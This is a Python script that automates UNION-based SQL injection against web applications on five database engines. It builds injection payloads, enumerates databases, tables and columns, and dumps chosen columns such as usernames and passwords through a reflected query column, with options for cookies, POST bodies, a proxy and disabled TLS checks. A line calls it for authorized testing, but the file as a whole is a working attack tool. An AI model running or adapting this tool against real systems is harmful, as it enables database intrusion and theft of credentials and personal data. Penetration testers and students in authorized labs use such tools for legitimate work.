#!/usr/bin/env python3
"""
UNION-based SQLi, multi-engine and multi-lab. For authorized testing only.

First, by hand: number of columns (--cols, with ORDER BY) and reflected column (--vis).
Then enumerate/dump by reading between the markers ST4RT<data>3ND3 in the response.

Multi-lab: GET/POST (--method/--data with optional *), headers/cookie, Burp proxy, insecure TLS,
configurable break-out (--prefix / --suffix).

Examples:
  python3 sqli_union_multi.py --engine mysql --url 'http://host/search?sku=*' --cols 3 --vis 2
  python3 sqli_union_multi.py --engine mysql --url 'http://host/item?id=1*' --prefix ' ' --cols 3 --vis 2 --table users --dumpcols id,username,password
  python3 sqli_union_multi.py --engine mssql --url 'http://host/x?sku=*' --cols 3 --vis 2 --db corp
* marks the injection point; string -> --prefix ' , numeric -> --prefix ' '.
"""
import requests, re, sys, argparse, html, json
from urllib.parse import quote
try: requests.packages.urllib3.disable_warnings()
except Exception: pass

RX = re.compile(r"ST4RT(.*?)3ND3", re.S)
# The markers are assembled by the database, so a page that echoes the payload back
# never contains them: only real query output does.
CONCAT = {
    "mysql":    "concat('ST4','RT',({e}),'3N','D3')",
    "postgres": "'ST4'||'RT'||({e})||'3N'||'D3'",
    "mssql":    "'ST4'+'RT'+({e})+'3N'+'D3'",
    "oracle":   "'ST4'||'RT'||({e})||'3N'||'D3'",
    "sqlite":   "'ST4'||'RT'||({e})||'3N'||'D3'",
}
FROMCL = {"oracle": " FROM dual"}

QUERIES = {
  "mysql": {"version":"SELECT @@version","db":"SELECT database()",
    "schemas":"SELECT group_concat(schema_name SEPARATOR 0x0a) FROM information_schema.schemata",
    "tables":"SELECT group_concat(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE table_schema=database()",
    "tables_db":"SELECT group_concat(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE table_schema='{db}'",
    "cols":"SELECT group_concat(column_name SEPARATOR 0x0a) FROM information_schema.columns WHERE table_name='{t}'",
    "cols_db":"SELECT group_concat(column_name SEPARATOR 0x0a) FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{t}'",
    "dump":"SELECT group_concat({c} SEPARATOR 0x0a) FROM {t}",
    "dump_db":"SELECT group_concat({c} SEPARATOR 0x0a) FROM {db}.{t}"},
  "postgres": {"version":"SELECT version()","db":"SELECT current_database()",
    "schemas":"SELECT string_agg(schema_name,chr(10)) FROM information_schema.schemata",
    "tables":"SELECT string_agg(table_name,chr(10)) FROM information_schema.tables WHERE table_schema='public'",
    "tables_db":"SELECT string_agg(table_name,chr(10)) FROM information_schema.tables WHERE table_schema='{db}'",
    "cols":"SELECT string_agg(column_name,chr(10)) FROM information_schema.columns WHERE table_name='{t}'",
    "cols_db":"SELECT string_agg(column_name,chr(10)) FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{t}'",
    "dump":"SELECT string_agg({c},chr(10)) FROM {t}",
    "dump_db":"SELECT string_agg({c},chr(10)) FROM {db}.{t}"},
  "mssql": {"version":"SELECT @@version","db":"SELECT DB_NAME()",
    "schemas":"SELECT STRING_AGG(name,char(10)) FROM sys.databases",
    "tables":"SELECT STRING_AGG(table_name,char(10)) FROM information_schema.tables",
    "tables_db":"SELECT STRING_AGG(table_name,char(10)) FROM {db}.information_schema.tables",
    "cols":"SELECT STRING_AGG(column_name,char(10)) FROM information_schema.columns WHERE table_name='{t}'",
    "cols_db":"SELECT STRING_AGG(column_name,char(10)) FROM {db}.information_schema.columns WHERE table_name='{t}'",
    "dump":"SELECT STRING_AGG(CONCAT({c}),char(10)) FROM {t}",
    "dump_db":"SELECT STRING_AGG(CONCAT({c}),char(10)) FROM {db}..{t}"},
  "oracle": {"version":"SELECT banner FROM v$version WHERE rownum=1","db":"SELECT global_name FROM global_name",
    "schemas":"SELECT LISTAGG(username,chr(10)) WITHIN GROUP (ORDER BY username) FROM all_users",
    "tables":"SELECT LISTAGG(table_name,chr(10)) WITHIN GROUP (ORDER BY table_name) FROM user_tables",
    "tables_db":"SELECT LISTAGG(table_name,chr(10)) WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='{db}'",
    "cols":"SELECT LISTAGG(column_name,chr(10)) WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE table_name='{t}'",
    "cols_db":"SELECT LISTAGG(column_name,chr(10)) WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE owner='{db}' AND table_name='{t}'",
    "dump":"SELECT LISTAGG({c},chr(10)) WITHIN GROUP (ORDER BY rownum) FROM {t}",
    "dump_db":"SELECT LISTAGG({c},chr(10)) WITHIN GROUP (ORDER BY rownum) FROM {db}.{t}"},
  "sqlite": {"version":"SELECT sqlite_version()","db":"SELECT 'main'",
    "schemas":"SELECT group_concat(name,char(10)) FROM pragma_database_list",
    "tables":"SELECT group_concat(name,char(10)) FROM sqlite_master WHERE type='table'",
    "tables_db":"SELECT group_concat(name,char(10)) FROM sqlite_master WHERE type='table'",
    "cols":"SELECT group_concat(name,char(10)) FROM pragma_table_info('{t}')",
    "cols_db":"SELECT group_concat(name,char(10)) FROM pragma_table_info('{t}')",
    "dump":"SELECT group_concat({c},char(10)) FROM {t}",
    "dump_db":"SELECT group_concat({c},char(10)) FROM {t}"},
}

def headers_from(args):
    h = {}
    for item in (args.header or []):
        if ":" in item:
            k, v = item.split(":", 1); h[k.strip()] = v.strip()
    if args.cookie: h["Cookie"] = args.cookie
    return h

def body_encode(data, payload):
    """URL-encode for form bodies; JSON-escape when the body is JSON."""
    if data.lstrip()[:1] in ("{", "["):
        return json.dumps(payload)[1:-1]
    return quote(payload, safe="")

def send(args, payload):
    url, data, params = args.url, args.data, None
    if "*" in url:
        url = url.replace("*", quote(payload, safe=""))
    elif data and "*" in data:
        data = data.replace("*", body_encode(data, payload))
    elif data:
        data = re.sub(r'((^|&)' + re.escape(args.param) + r'=)[^&]*',
                      lambda m: m.group(1) + quote(payload, safe=""), data)
    else:
        params = {args.param: payload}
    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    r = requests.request(args.method, url, params=params,
                         data=(data if args.method.upper() != "GET" else None),
                         headers=headers_from(args), proxies=proxies,
                         verify=not args.insecure, timeout=args.timeout, allow_redirects=True)
    return html.unescape(r.text)

def fetch(args, text_expr):
    wrapped = CONCAT[args.engine].replace("{e}", "(" + text_expr + ")")
    items = [wrapped if i == args.vis else "NULL" for i in range(1, args.cols + 1)]
    core = "UNION SELECT " + ",".join(items) + FROMCL.get(args.engine, "")
    payload = " ".join(x for x in [args.prefix, core, args.suffix] if x).rstrip()
    m = RX.search(send(args, payload))
    if not m:
        sys.stderr.write("[!] no reflection. Check --cols/--vis/--prefix. Payload:\n  " + payload + "\n")
        return None
    return m.group(1)

def join_cols(engine, cols):
    if engine == "mysql":  return ",0x3a,".join(cols)
    if engine == "mssql":  return ",':',".join(cols)
    return "||':'||".join(cols)

if __name__ == "__main__":
    ap = argparse.ArgumentParser(
        prog="sqli_union_multi.py",
        description="UNION-based SQLi, multi-engine and multi-lab. Enumerates version, DB, databases/schemas, "
                    "tables and columns, and dumps data through a reflected UNION column.",
        epilog="Find --cols FIRST (ORDER BY) and --vis (' UNION SELECT 'a','b','c'-- -). Examples:\n"
               "  python3 sqli_union_multi.py --engine mysql --url 'http://host/search?sku=*' --cols 3 --vis 2\n"
               "  python3 sqli_union_multi.py --engine mysql --url 'http://host/item?id=1*' --prefix ' ' --cols 3 --vis 2 --table users --dumpcols id,username,password\n"
               "  python3 sqli_union_multi.py --engine mssql --url 'http://host/x?sku=*' --cols 3 --vis 2 --db corp\n"
               "* in --url or --data = injection point (recommended). Without *, it injects in --param.",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--engine", required=True, choices=list(QUERIES.keys()), help="target DB engine")
    ap.add_argument("--url", required=True, help="target URL (may contain * as the injection point)")
    ap.add_argument("--param", default="sku", help="parameter to inject when no * is present (default: sku)")
    ap.add_argument("--cols", type=int, required=True, help="number of SELECT columns (ORDER BY)")
    ap.add_argument("--vis",  type=int, required=True, help="reflected column, 1-indexed")
    ap.add_argument("--method", default="GET", help="GET or POST (default: GET)")
    ap.add_argument("--data", help="POST body (may contain *)")
    ap.add_argument("--header", action="append", help="header 'K: V' (repeatable)")
    ap.add_argument("--cookie", help="full Cookie header")
    ap.add_argument("--proxy", help="proxy, e.g. http://127.0.0.1:8080 (Burp)")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification")
    ap.add_argument("--timeout", type=int, default=15, help="per-request timeout (default: 15)")
    ap.add_argument("--prefix", default="'", help="break-out before the UNION (default: ' for string; numeric: ' ')")
    ap.add_argument("--suffix", default="-- -", help="closing comment (default: -- - ; or #)")
    ap.add_argument("--db", help="database/schema to enumerate (current one if omitted)")
    ap.add_argument("--table", help="table for columns / dump")
    ap.add_argument("--dumpcols", help="columns to dump, e.g. id,username,password")
    args = ap.parse_args()
    q = QUERIES[args.engine]
    DB = args.db.upper() if (args.db and args.engine == "oracle") else args.db
    T  = args.table.upper() if (args.table and args.engine == "oracle") else args.table

    def go(label, expr):
        print(f"\n=== {label} ==="); print(fetch(args, expr) or "")

    go("version", q["version"]); go("current db", q["db"]); go("schemas/databases", q["schemas"])
    if args.db:
        go(f"tables in {args.db}", q["tables_db"].format(db=DB))
    else:
        go("tables (current db)", q["tables"])
    if args.table:
        if args.db: go(f"columns {args.db}.{args.table}", q["cols_db"].format(db=DB, t=T))
        else:       go(f"columns {args.table}", q["cols"].format(t=T))
        if args.dumpcols:
            c = join_cols(args.engine, [x.strip() for x in args.dumpcols.split(",")])
            if args.db: go(f"dump {args.db}.{args.table}", q["dump_db"].format(c=c, db=DB, t=T))
            else:       go(f"dump {args.table}", q["dump"].format(c=c, t=T))
